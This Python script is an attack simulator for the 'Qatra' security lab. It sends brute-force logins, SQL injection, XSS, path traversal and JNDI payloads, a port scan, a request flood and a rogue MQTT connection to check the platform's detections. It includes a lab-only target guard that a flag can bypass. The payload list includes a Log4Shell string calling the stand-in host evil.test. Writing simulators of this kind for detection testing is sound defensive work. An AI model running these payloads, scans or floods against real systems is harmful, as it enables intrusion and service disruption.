#!/usr/bin/env python3
"""Qatra attack simulator: demo traffic for OUR OWN lab environment only (stdlib only, no exploits).

  attack.py brute-force  --target http://127.0.0.1:8000 --email farmer@example.com [--attempts 8]
  attack.py injection    --target http://127.0.0.1:8000            # SQLi / XSS / traversal payloads against the API
  attack.py port-scan    --target 127.0.0.1 [--ports 1-1024]        # TCP connect scan (nmap -sT equivalent)
  attack.py flood        --target http://127.0.0.1:8000 --rps 120 --seconds 3     # low-rate request flood (rate-limit / dos rule)
  attack.py rogue-mqtt   --target 127.0.0.1 --port 8883            # MQTT CONNECT with an unknown client id (no certificate)
  attack.py report       --target http://127.0.0.1:8000            # needs QATRA_TOKEN (super_admin access token): prints detection -> case -> actions -> evidence

Safety: refuses any target that is not loopback / RFC1918 / .local / .lab unless --i-own-this is given. Note the playbooks never auto-block loopback or
allowlisted IPs, so from 127.0.0.1 you will see detections and cases but no blocks: run the simulator from another lab machine to see the full response."""
import argparse
import ipaddress
import json
import os
import socket
import ssl
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request


def lab_only(target: str, allow: bool) -> None:
    host = urllib.parse.urlparse(target if "//" in target else "//" + target).hostname or target
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(host))
        ok = ip.is_loopback or ip.is_private
    except OSError:
        ok = False
    if not (ok or host.endswith((".local", ".lab")) or allow):
        sys.exit(f"refusing: {host} is not a lab address (loopback / private). Use --i-own-this only on systems you own.")


def http(method: str, url: str, body: dict | None = None, headers: dict | None = None) -> int:
    req = urllib.request.Request(url, method=method, data=json.dumps(body).encode() if body is not None else None, headers={"Content-Type": "application/json", **(headers or {})})
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except OSError:
        return 0


def brute_force(a) -> None:
    for i in range(a.attempts):
        code = http("POST", f"{a.target}/api/v1/auth/login", {"email": a.email, "password": f"wrong-password-{i}"})
        print(f"attempt {i + 1}: HTTP {code}")
        time.sleep(0.2)


PAYLOADS = ["' OR '1'='1", "' UNION SELECT NULL,username,password FROM users--", "1; DROP TABLE users;--", "<script>alert(1)</script>", "<img src=x onerror=alert(document.cookie)>",
            "../../../etc/passwd", "${jndi:ldap://evil.test/a}", "' AND SLEEP(5)--"]


def injection(a) -> None:
    for p in PAYLOADS:
        print(f"{p[:40]:42} -> HTTP {http('GET', f'{a.target}/api/v1/crops?q=' + urllib.parse.quote(p))}")
        time.sleep(0.3)


def hostof(t: str) -> str:
    return urllib.parse.urlparse(t if "//" in t else "//" + t).hostname or t


def port_scan(a) -> None:
    lo, _, hi = a.ports.partition("-")
    open_ports = []
    for port in range(int(lo), int(hi or lo) + 1):
        s = socket.socket()
        s.settimeout(0.15)
        if s.connect_ex((hostof(a.target), port)) == 0:
            open_ports.append(port)
        s.close()
    print("open ports:", open_ports or "none")
    print("NOTE: the cloud API does not see raw TCP scans; port_scan detections come from flow records shipped by the gateway (security_events type 'flow').")


def flood(a) -> None:
    stop, sent, codes = time.time() + a.seconds, [0], {}

    def worker():
        while time.time() < stop:
            c = http("GET", f"{a.target}/api/v1/crops")
            codes[c] = codes.get(c, 0) + 1
            sent[0] += 1
            time.sleep(max(0.0, 1.0 / (a.rps / a.threads)))
    ts = [threading.Thread(target=worker) for _ in range(a.threads)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    print(f"sent {sent[0]} requests in {a.seconds}s; status codes: {codes}")


def rogue_mqtt(a) -> None:
    cid = b"rogue-esp-" + os.urandom(2).hex().encode()
    var = b"\x00\x04MQTT\x04\x02\x00\x3c" + len(cid).to_bytes(2, "big") + cid
    pkt = b"\x10" + bytes([len(var)]) + var
    ctx = ssl.create_default_context()
    ctx.check_hostname, ctx.verify_mode = False, ssl.CERT_NONE
    try:
        with socket.create_connection((hostof(a.target), a.port), timeout=5) as raw, ctx.wrap_socket(raw) as s:
            s.sendall(pkt)
            print("broker replied:", s.recv(4).hex() or "(closed)")
    except OSError as e:
        print("connection refused/closed by the broker (expected with mTLS + ACL):", e)
    print("NOTE: the unauthorized_access case appears when the gateway reports the broker rejection (security_events 'mqtt_unknown_client').")


def report(a) -> None:
    tok = os.environ.get("QATRA_TOKEN") or sys.exit("set QATRA_TOKEN to a super_admin access token")
    h = {"Authorization": f"Bearer {tok}"}

    def get(path):
        with urllib.request.urlopen(urllib.request.Request(f"{a.target}/api/v1{path}", headers=h), timeout=10) as r:
            return json.load(r)
    for c in get("/security/cases?limit=5")["items"]:
        d = get(f"/security/cases/{c['id']}")
        ev = get(f"/security/cases/{c['id']}/evidence")["items"]
        reps = get(f"/security/cases/{c['id']}/reports")["items"]
        print(f"{c['case_number']} [{c['severity']}] {c['title']}\n  actions : {[(x['action'], x['status']) for x in d['actions']]}\n  evidence: {len(ev)} items, reports: {len(reps)}")


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--i-own-this", action="store_true")
    sub = ap.add_subparsers(dest="cmd", required=True)
    for n, fn, extra in (("brute-force", brute_force, [("--email", {"default": "farmer@example.com"}), ("--attempts", {"type": int, "default": 8})]), ("injection", injection, []),
                         ("port-scan", port_scan, [("--ports", {"default": "1-1024"})]), ("flood", flood, [("--rps", {"type": int, "default": 120}), ("--seconds", {"type": int, "default": 3}), ("--threads", {"type": int, "default": 4})]),
                         ("rogue-mqtt", rogue_mqtt, [("--port", {"type": int, "default": 8883})]), ("report", report, [])):
        p = sub.add_parser(n)
        p.add_argument("--target", default="127.0.0.1" if n in ("port-scan", "rogue-mqtt") else "http://127.0.0.1:8000")
        p.add_argument("--i-own-this", action="store_true")
        for flag, kw in extra:
            p.add_argument(flag, **kw)
        p.set_defaults(fn=fn)
    a = ap.parse_args()
    lab_only(a.target, a.i_own_this)
    a.fn(a)


if __name__ == "__main__":
    main()
